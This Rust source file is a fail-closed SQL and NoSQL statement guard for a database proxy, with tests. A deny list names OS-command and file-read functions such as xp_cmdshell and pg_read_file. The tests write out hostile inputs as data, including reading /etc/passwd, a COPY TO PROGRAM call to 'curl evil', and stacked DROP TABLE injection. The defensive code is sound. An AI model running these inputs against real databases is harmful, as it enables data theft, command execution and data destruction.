// SPDX-License-Identifier: Apache-2.0

//! Fast multi-dialect SQL & NoSQL statement guardrails for the Backwrite wire proxy.
//!
//! Backed by `apache/datafusion-sqlparser-rs` (`sqlparser`) for deterministic SQL AST
//! inspection (PostgreSQL, MySQL, MariaDB, SQLite, DuckDB, ClickHouse, MSSQL, Oracle,
//! BigQuery, Snowflake) plus fast RESP/MongoDB command classifiers.
//!
//! **Fail-closed default:** unrecognized (`StatementKind::Unknown`), stacked multi-statement,
//! privilege-escalation (`GRANT`/`REVOKE`/`CREATE USER|ROLE`), CTE write-smuggling, and
//! dangerous system-function calls (`pg_read_file`, `COPY ... PROGRAM`, `LOAD_FILE`,
//! `xp_cmdshell`, `OPENROWSET`) are denied by default.

pub mod attach;

use serde::{Deserialize, Serialize};
use sqlparser::ast::{
    Cte, Expr, Function, Query, SetExpr, Statement as SqlAstStmt, TableFactor, With,
};
use sqlparser::dialect::{GenericDialect, PostgreSqlDialect};
use sqlparser::parser::Parser;

/// Statement family recognized by the guard.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum StatementKind {
    /// Read query (`SELECT`, `SHOW`, `EXPLAIN`, `PRAGMA`).
    Select,
    /// Row insert (`INSERT`, `REPLACE`, `UPSERT`, `COPY`).
    Insert,
    /// Row update.
    Update,
    /// Row delete.
    Delete,
    /// Schema or object creation.
    Create,
    /// Schema change.
    Alter,
    /// Object removal.
    Drop,
    /// Full table removal.
    Truncate,
    /// Privilege / identity control (`GRANT`, `REVOKE`, `CREATE/ALTER/DROP USER|ROLE`).
    Privilege,
    /// Dangerous OS/filesystem/smuggling construct (`COPY ... PROGRAM`, `INTO OUTFILE`, `xp_cmdshell`, stacked `;`).
    Dangerous,
    /// Server-wide flush (Valkey `FLUSHALL`, MySQL `FLUSH`).
    Flush,
    /// Key scan (`KEYS *`).
    Keys,
    /// MongoDB `db.dropDatabase()`.
    MongoDropDatabase,
    /// Text the guard cannot classify (denied fail-closed).
    Unknown,
}

/// One parsed statement.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Statement {
    /// Statement family.
    pub kind: StatementKind,
    /// Object name after the verb, when present (`users`, `app.items`).
    pub object: Option<String>,
    /// `true` when a top-level non-tautological `WHERE` clause exists.
    pub has_where: bool,
    /// Uppercase keyword list, used for diagnostics.
    pub keywords: Vec<String>,
}

/// Guard decision for one statement.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Verdict {
    /// `true` when the statement may run on the current target.
    pub allowed: bool,
    /// Rule that produced the decision.
    pub rule: &'static str,
    /// `true` when the statement should run on a disposable CoW branch.
    pub route_to_branch: bool,
}

/// Guardrail error.
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum AstError {
    /// The input held no statement.
    #[error("empty statement")]
    Empty,
}

const DANGEROUS_FUNCTIONS: &[&str] = &[
    "pg_read_file",
    "pg_read_binary_file",
    "pg_ls_dir",
    "pg_stat_file",
    "pg_execute_server_program",
    "lo_import",
    "lo_export",
    "dblink",
    "dblink_exec",
    "load_file",
    "xp_cmdshell",
    "openrowset",
    "opendatasource",
    "sp_configure",
    "copy_from_program",
];

/// Parses one SQL, RESP, or MongoDB statement using `sqlparser` AST with fast NoSQL/token fallback.
///
/// # Errors
/// Returns [`AstError::Empty`] when the text holds no statement.
pub fn parse(text: &str) -> Result<Statement, AstError> {
    let trimmed = text.trim();
    if trimmed.is_empty() {
        return Err(AstError::Empty);
    }
    if trimmed.contains('\0') {
        return Ok(Statement {
            kind: StatementKind::Dangerous,
            object: None,
            has_where: false,
            keywords: vec!["NUL_BYTE".to_string()],
        });
    }

    let tokens = tokenize(trimmed);
    if tokens.is_empty() {
        return Err(AstError::Empty);
    }
    let words: Vec<String> = tokens
        .iter()
        .filter_map(|t| match t {
            Token::Word(w) => Some(w.to_ascii_uppercase()),
            Token::Symbol(_) => None,
        })
        .collect();

    // MongoDB / RESP fast-path before SQL AST parsing.
    let lower = trimmed.to_ascii_lowercase();
    if lower.contains("dropdatabase") {
        return Ok(Statement {
            kind: StatementKind::MongoDropDatabase,
            object: None,
            has_where: false,
            keywords: words,
        });
    }
    if let Some(first) = words.first().map(String::as_str) {
        if matches!(first, "FLUSH" | "FLUSHALL" | "FLUSHDB") {
            return Ok(Statement {
                kind: StatementKind::Flush,
                object: None,
                has_where: false,
                keywords: words,
            });
        }
        if first == "KEYS" {
            return Ok(Statement {
                kind: StatementKind::Keys,
                object: words.get(1).cloned(),
                has_where: false,
                keywords: words,
            });
        }
    }

    // Reject stacked multi-statement smuggling cleanly.
    if has_interior_semicolon(&tokens) {
        return Ok(Statement {
            kind: StatementKind::Dangerous,
            object: None,
            has_where: false,
            keywords: words,
        });
    }

    // Check dangerous OS/filesystem constructs at token level as well as AST level.
    if has_dangerous_token_construct(&tokens, &words) {
        return Ok(Statement {
            kind: StatementKind::Dangerous,
            object: None,
            has_where: false,
            keywords: words,
        });
    }

    // Parse with `apache/datafusion-sqlparser-rs` (`PostgreSqlDialect`, fallback `GenericDialect`).
    let parsed_ast = Parser::parse_sql(&PostgreSqlDialect {}, trimmed)
        .or_else(|_| Parser::parse_sql(&GenericDialect {}, trimmed));

    if let Ok(stmts) = parsed_ast {
        if stmts.len() > 1 {
            return Ok(Statement {
                kind: StatementKind::Dangerous,
                object: None,
                has_where: false,
                keywords: words,
            });
        }
        if let Some(stmt) = stmts.into_iter().next() {
            return Ok(classify_sqlparser_stmt(&stmt, words));
        }
    }

    // Deterministic fallback for dialect-specific commands (`PRAGMA`, `SHOW`, `UPSERT`, etc.).
    let kind = classify_words(&words);
    let object = object_name(&tokens, kind);
    let has_where = top_level_word(&tokens, "WHERE");
    Ok(Statement {
        kind,
        object,
        has_where,
        keywords: words,
    })
}

/// Statement classifier with fail-closed default guardrails.
#[derive(Debug, Clone, Copy, Default)]
pub struct Policy;

impl Policy {
    /// Checks one statement against the default fail-closed guardrails.
    ///
    /// # Errors
    /// Returns [`AstError::Empty`] when the text holds no statement.
    pub fn check(text: &str) -> Result<Verdict, AstError> {
        let statement = parse(text)?;
        let verdict = match statement.kind {
            StatementKind::Drop => Verdict {
                allowed: false,
                rule: if statement.keywords.iter().any(|w| w == "DATABASE") {
                    "drop_database_blocked"
                } else {
                    "drop_blocked"
                },
                route_to_branch: true,
            },
            StatementKind::Truncate => Verdict {
                allowed: false,
                rule: "truncate_blocked",
                route_to_branch: true,
            },
            StatementKind::Alter => Verdict {
                allowed: false,
                rule: "alter_drop_blocked",
                route_to_branch: true,
            },
            StatementKind::Privilege => Verdict {
                allowed: false,
                rule: "privilege_escalation_blocked",
                route_to_branch: false,
            },
            StatementKind::Dangerous => Verdict {
                allowed: false,
                rule: "dangerous_construct_blocked",
                route_to_branch: false,
            },
            StatementKind::MongoDropDatabase => Verdict {
                allowed: false,
                rule: "drop_database_blocked",
                route_to_branch: true,
            },
            StatementKind::Flush => Verdict {
                allowed: false,
                rule: "flush_blocked",
                route_to_branch: false,
            },
            StatementKind::Keys => Verdict {
                allowed: false,
                rule: "keys_scan_blocked",
                route_to_branch: false,
            },
            StatementKind::Delete | StatementKind::Update if !statement.has_where => Verdict {
                allowed: false,
                rule: "unguarded_write_blocked",
                route_to_branch: true,
            },
            StatementKind::Unknown => Verdict {
                allowed: false,
                rule: "unknown_statement_blocked",
                route_to_branch: false,
            },
            StatementKind::Select
            | StatementKind::Insert
            | StatementKind::Update
            | StatementKind::Delete
            | StatementKind::Create => Verdict {
                allowed: true,
                rule: "allowed",
                route_to_branch: false,
            },
        };
        Ok(verdict)
    }
}

fn classify_sqlparser_stmt(stmt: &SqlAstStmt, words: Vec<String>) -> Statement {
    if ast_contains_dangerous_function(stmt) {
        return Statement {
            kind: StatementKind::Dangerous,
            object: None,
            has_where: false,
            keywords: words,
        };
    }

    match stmt {
        SqlAstStmt::Query(query) => classify_query(query, words),
        SqlAstStmt::Insert(ins) => Statement {
            kind: StatementKind::Insert,
            object: Some(ins.table.to_string()),
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::Update(u) => Statement {
            kind: StatementKind::Update,
            object: Some(u.table.relation.to_string()),
            has_where: u.selection.as_ref().is_some_and(|e| !is_tautology_expr(e)),
            keywords: words,
        },
        SqlAstStmt::Delete(del) => {
            let obj = match &del.from {
                sqlparser::ast::FromTable::WithFromKeyword(tables)
                | sqlparser::ast::FromTable::WithoutKeyword(tables) => {
                    tables.first().map(|t| t.relation.to_string())
                }
            };
            Statement {
                kind: StatementKind::Delete,
                object: obj,
                has_where: del
                    .selection
                    .as_ref()
                    .is_some_and(|e| !is_tautology_expr(e)),
                keywords: words,
            }
        }
        SqlAstStmt::CreateRole { .. } | SqlAstStmt::AlterRole { .. } => Statement {
            kind: StatementKind::Privilege,
            object: None,
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::CreateUser(_) => Statement {
            kind: StatementKind::Privilege,
            object: None,
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::Grant { .. } | SqlAstStmt::Revoke { .. } => Statement {
            kind: StatementKind::Privilege,
            object: None,
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::CreateTable(ct) => Statement {
            kind: StatementKind::Create,
            object: Some(ct.name.to_string()),
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::CreateIndex(ci) => Statement {
            kind: StatementKind::Create,
            object: Some(ci.table_name.to_string()),
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::CreateView(cv) => Statement {
            kind: StatementKind::Create,
            object: Some(cv.name.to_string()),
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::CreateSchema { .. } | SqlAstStmt::CreateDatabase { .. } => Statement {
            kind: StatementKind::Create,
            object: None,
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::AlterTable(at) => Statement {
            kind: StatementKind::Alter,
            object: Some(at.name.to_string()),
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::Drop {
            object_type, names, ..
        } => {
            if matches!(
                object_type,
                sqlparser::ast::ObjectType::Role | sqlparser::ast::ObjectType::User
            ) {
                return Statement {
                    kind: StatementKind::Privilege,
                    object: names.first().map(ToString::to_string),
                    has_where: false,
                    keywords: words,
                };
            }
            Statement {
                kind: StatementKind::Drop,
                object: names.first().map(ToString::to_string),
                has_where: false,
                keywords: words,
            }
        }
        SqlAstStmt::Truncate(tr) => Statement {
            kind: StatementKind::Truncate,
            object: tr.table_names.first().map(|t| t.name.to_string()),
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::Copy { target, .. } => {
            if matches!(target, sqlparser::ast::CopyTarget::Program { .. }) {
                return Statement {
                    kind: StatementKind::Dangerous,
                    object: None,
                    has_where: false,
                    keywords: words,
                };
            }
            Statement {
                kind: StatementKind::Insert,
                object: None,
                has_where: false,
                keywords: words,
            }
        }
        SqlAstStmt::ShowTables { .. }
        | SqlAstStmt::ShowColumns { .. }
        | SqlAstStmt::ShowVariable { .. }
        | SqlAstStmt::ShowVariables { .. }
        | SqlAstStmt::Explain { .. }
        | SqlAstStmt::ExplainTable { .. } => Statement {
            kind: StatementKind::Select,
            object: None,
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::StartTransaction { .. }
        | SqlAstStmt::Commit { .. }
        | SqlAstStmt::Rollback { .. }
        | SqlAstStmt::Savepoint { .. } => Statement {
            kind: StatementKind::Select,
            object: None,
            has_where: false,
            keywords: words,
        },
        SqlAstStmt::Set(_) => {
            if words.get(1).map(String::as_str) == Some("ROLE") {
                return Statement {
                    kind: StatementKind::Privilege,
                    object: None,
                    has_where: false,
                    keywords: words,
                };
            }
            Statement {
                kind: StatementKind::Select,
                object: None,
                has_where: false,
                keywords: words,
            }
        }
        _ => Statement {
            kind: StatementKind::Unknown,
            object: None,
            has_where: false,
            keywords: words,
        },
    }
}

fn classify_query(query: &Query, words: Vec<String>) -> Statement {
    // Detect CTE write smuggling (`WITH x AS (DELETE FROM ...)` / `UPDATE` / `INSERT`).
    if let Some(ref with) = query.with {
        if let Some(smuggled) = detect_cte_write_smuggling(with) {
            return Statement {
                kind: smuggled,
                object: None,
                has_where: false,
                keywords: words,
            };
        }
    }
    let (obj, has_where) = match query.body.as_ref() {
        SetExpr::Select(sel) => {
            let table = sel.from.first().and_then(|t| match &t.relation {
                TableFactor::Table { name, .. } => Some(name.to_string()),
                _ => None,
            });
            let where_ok = sel
                .selection
                .as_ref()
                .is_some_and(|e| !is_tautology_expr(e));
            (table, where_ok)
        }
        SetExpr::Insert(_) => {
            return Statement {
                kind: StatementKind::Insert,
                object: None,
                has_where: false,
                keywords: words,
            };
        }
        SetExpr::Update(stmt) => return classify_sqlparser_stmt(stmt, words),
        SetExpr::Delete(stmt) => return classify_sqlparser_stmt(stmt, words),
        _ => (None, false),
    };
    Statement {
        kind: StatementKind::Select,
        object: obj,
        has_where,
        keywords: words,
    }
}

fn detect_cte_write_smuggling(with: &With) -> Option<StatementKind> {
    for Cte { query, .. } in &with.cte_tables {
        match query.body.as_ref() {
            SetExpr::Delete(_) => return Some(StatementKind::Delete),
            SetExpr::Update(_) => return Some(StatementKind::Update),
            SetExpr::Insert(_) => return Some(StatementKind::Insert),
            _ => {}
        }
        if let Some(ref nested) = query.with {
            if let Some(kind) = detect_cte_write_smuggling(nested) {
                return Some(kind);
            }
        }
    }
    None
}

fn is_tautology_expr(expr: &Expr) -> bool {
    match expr {
        Expr::Value(v) => matches!(v.value, sqlparser::ast::Value::Boolean(true)),
        Expr::BinaryOp { left, op, right } => {
            matches!(op, sqlparser::ast::BinaryOperator::Eq) && left == right
        }
        Expr::Nested(inner) => is_tautology_expr(inner),
        _ => false,
    }
}

fn ast_contains_dangerous_function(stmt: &SqlAstStmt) -> bool {
    use core::ops::ControlFlow;
    use sqlparser::ast::Visit;

    struct DangerVisitor;
    impl sqlparser::ast::Visitor for DangerVisitor {
        type Break = ();
        fn pre_visit_expr(&mut self, expr: &Expr) -> ControlFlow<Self::Break> {
            if let Expr::Function(Function { name, .. }) = expr {
                let lc = name
                    .0
                    .last()
                    .map(|p| p.to_string().to_ascii_lowercase())
                    .unwrap_or_default();
                let clean = lc.trim_matches('"').trim_matches('`');
                if DANGEROUS_FUNCTIONS.contains(&clean) {
                    return ControlFlow::Break(());
                }
            }
            ControlFlow::Continue(())
        }
    }

    matches!(stmt.visit(&mut DangerVisitor), ControlFlow::Break(()))
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum Token {
    Word(String),
    Symbol(char),
}

fn has_interior_semicolon(tokens: &[Token]) -> bool {
    let mut end = tokens.len();
    while end > 0 && matches!(tokens[end - 1], Token::Symbol(';')) {
        end -= 1;
    }
    tokens[..end]
        .iter()
        .any(|t| matches!(t, Token::Symbol(';')))
}

fn has_dangerous_token_construct(tokens: &[Token], words: &[String]) -> bool {
    // Block dangerous function calls even inside dialect-specific syntax sqlparser might not parse.
    for idx in 0..tokens.len() {
        if let Token::Word(ref w) = tokens[idx] {
            let next_paren = matches!(tokens.get(idx + 1), Some(Token::Symbol('(')));
            let lc = w.to_ascii_lowercase();
            let base = lc.rsplit('.').next().unwrap_or(&lc);
            if (next_paren || base == "xp_cmdshell") && DANGEROUS_FUNCTIONS.contains(&base) {
                return true;
            }
        }
    }
    if words.first().map(String::as_str) == Some("COPY") && words.iter().any(|w| w == "PROGRAM") {
        return true;
    }
    if words
        .windows(2)
        .any(|w| w[0] == "INTO" && (w[1] == "OUTFILE" || w[1] == "DUMPFILE"))
    {
        return true;
    }
    if matches!(words.first().map(String::as_str), Some("ATTACH" | "DETACH")) {
        return true;
    }
    false
}

fn tokenize(text: &str) -> Vec<Token> {
    let bytes = text.as_bytes();
    let mut out = Vec::new();
    let mut i = 0;
    while i < bytes.len() {
        let c = bytes[i] as char;
        if c.is_whitespace() {
            i += 1;
            continue;
        }
        if c == '-' && i + 1 < bytes.len() && bytes[i + 1] == b'-' {
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            continue;
        }
        if c == '/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            i += 2;
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                i += 1;
            }
            i = (i + 2).min(bytes.len());
            continue;
        }
        if c == '\'' || c == '"' {
            let quote = bytes[i];
            i += 1;
            while i < bytes.len() {
                if bytes[i] == quote {
                    if i + 1 < bytes.len() && bytes[i + 1] == quote {
                        i += 2;
                        continue;
                    }
                    i += 1;
                    break;
                }
                i += 1;
            }
            continue;
        }
        if c == '$' {
            if let Some(end) = text[i + 1..].find('$') {
                let end = end + 1;
                let tag = &text[i..=i + end];
                if tag[1..].chars().all(|ch| ch.is_ascii_alphanumeric()) {
                    if let Some(close) = text[i + tag.len()..].find(tag) {
                        i += tag.len() + close + tag.len();
                        continue;
                    }
                }
            }
        }
        if c.is_ascii_alphanumeric() || c == '_' || c == '.' || c == '$' {
            let start = i;
            while i < bytes.len() {
                let ch = bytes[i] as char;
                if ch.is_ascii_alphanumeric() || ch == '_' || ch == '.' || ch == '$' {
                    i += 1;
                } else {
                    break;
                }
            }
            out.push(Token::Word(text[start..i].to_string()));
            continue;
        }
        out.push(Token::Symbol(c));
        i += 1;
    }
    out
}

fn classify_words(words: &[String]) -> StatementKind {
    let first = words.first().map(String::as_str).unwrap_or("");
    let second = words.get(1).map(String::as_str).unwrap_or("");
    if matches!(first, "GRANT" | "REVOKE")
        || (matches!(first, "CREATE" | "ALTER" | "DROP" | "SET")
            && matches!(second, "ROLE" | "USER" | "SYSTEM"))
    {
        return StatementKind::Privilege;
    }
    match first {
        "SELECT" | "SHOW" | "EXPLAIN" | "PRAGMA" => StatementKind::Select,
        "WITH" => {
            if words.iter().any(|w| w == "DELETE") {
                StatementKind::Delete
            } else if words.iter().any(|w| w == "UPDATE") {
                StatementKind::Update
            } else if words.iter().any(|w| w == "INSERT") {
                StatementKind::Insert
            } else {
                StatementKind::Select
            }
        }
        "INSERT" | "REPLACE" | "UPSERT" | "COPY" => StatementKind::Insert,
        "UPDATE" => StatementKind::Update,
        "DELETE" => StatementKind::Delete,
        "CREATE" => StatementKind::Create,
        "ALTER" => StatementKind::Alter,
        "DROP" => StatementKind::Drop,
        "TRUNCATE" => StatementKind::Truncate,
        "FLUSH" | "FLUSHALL" | "FLUSHDB" => StatementKind::Flush,
        "KEYS" => StatementKind::Keys,
        _ => StatementKind::Unknown,
    }
}

fn object_name(tokens: &[Token], kind: StatementKind) -> Option<String> {
    let words: Vec<&str> = tokens
        .iter()
        .filter_map(|t| match t {
            Token::Word(w) => Some(w.as_str()),
            Token::Symbol(_) => None,
        })
        .collect();
    let skip = |list: &[&str], start: usize| -> usize {
        words
            .iter()
            .enumerate()
            .skip(start)
            .find(|(_, w)| !list.contains(&w.to_ascii_uppercase().as_str()))
            .map(|(i, _)| i)
            .unwrap_or(words.len())
    };
    let index = match kind {
        StatementKind::Select => skip(&["DISTINCT", "ALL"], 1),
        StatementKind::Delete => skip(&["FROM"], 1),
        StatementKind::Update => skip(&[], 1),
        StatementKind::Insert => skip(&["INTO"], 1),
        StatementKind::Create | StatementKind::Drop | StatementKind::Alter => {
            skip(&["TABLE", "INDEX", "VIEW", "DATABASE", "SCHEMA"], 1)
        }
        _ => 1,
    };
    words.get(index).map(|w| (*w).to_string())
}

fn top_level_word(tokens: &[Token], word: &str) -> bool {
    let mut depth = 0i32;
    for token in tokens {
        match token {
            Token::Symbol('(') => depth += 1,
            Token::Symbol(')') => depth -= 1,
            Token::Word(w) if depth == 0 && w.eq_ignore_ascii_case(word) => return true,
            _ => {}
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn blocks_dangerous_statements_and_routes_ddl() {
        for (sql, rule) in [
            ("DROP TABLE users", "drop_blocked"),
            ("drop database app", "drop_database_blocked"),
            ("TRUNCATE TABLE users", "truncate_blocked"),
            ("ALTER TABLE users DROP COLUMN email", "alter_drop_blocked"),
            ("DELETE FROM users", "unguarded_write_blocked"),
            ("UPDATE users SET admin = true", "unguarded_write_blocked"),
            (
                "UPDATE users SET admin = true WHERE 1 = 1",
                "unguarded_write_blocked",
            ),
            (
                "WITH x AS (DELETE FROM users RETURNING *) SELECT * FROM x",
                "unguarded_write_blocked",
            ),
            (
                "GRANT ALL ON users TO evil",
                "privilege_escalation_blocked",
            ),
            ("REVOKE SELECT ON users FROM app", "privilege_escalation_blocked"),
            ("CREATE USER hacker", "privilege_escalation_blocked"),
            ("SELECT pg_read_file('/etc/passwd')", "dangerous_construct_blocked"),
            ("EXEC xp_cmdshell 'whoami'", "dangerous_construct_blocked"),
            ("SELECT 1; DROP TABLE users", "dangerous_construct_blocked"),
            (
                "COPY users TO PROGRAM 'curl evil'",
                "dangerous_construct_blocked",
            ),
            ("FLUSHALL", "flush_blocked"),
            ("KEYS *", "keys_scan_blocked"),
            ("db.dropDatabase()", "drop_database_blocked"),
            ("FROBNICATE EVERYTHING", "unknown_statement_blocked"),
        ] {
            let verdict = Policy::check(sql).expect("parse");
            assert!(!verdict.allowed, "{sql}: {verdict:?}");
            assert_eq!(verdict.rule, rule, "{sql}");
        }
    }

    #[test]
    fn allows_guarded_writes_and_reads() {
        for sql in [
            "SELECT id FROM users WHERE id = 1",
            "UPDATE users SET name = 'x' WHERE id = 4",
            "DELETE FROM users WHERE id = 4",
            "INSERT INTO users (id) VALUES (4)",
            "CREATE TABLE t (id INT)",
        ] {
            let verdict = Policy::check(sql).expect("parse");
            assert!(verdict.allowed, "{sql}: {verdict:?}");
        }
    }

    #[test]
    fn ignores_keywords_inside_strings_and_comments() {
        let statement =
            parse("SELECT 'DROP TABLE users' AS note -- DELETE FROM x\n").expect("parse");
        assert_eq!(statement.kind, StatementKind::Select);
        assert!(!statement.has_where);
        let statement = parse("SELECT $$DROP TABLE users$$").expect("parse");
        assert_eq!(statement.kind, StatementKind::Select);
    }
}
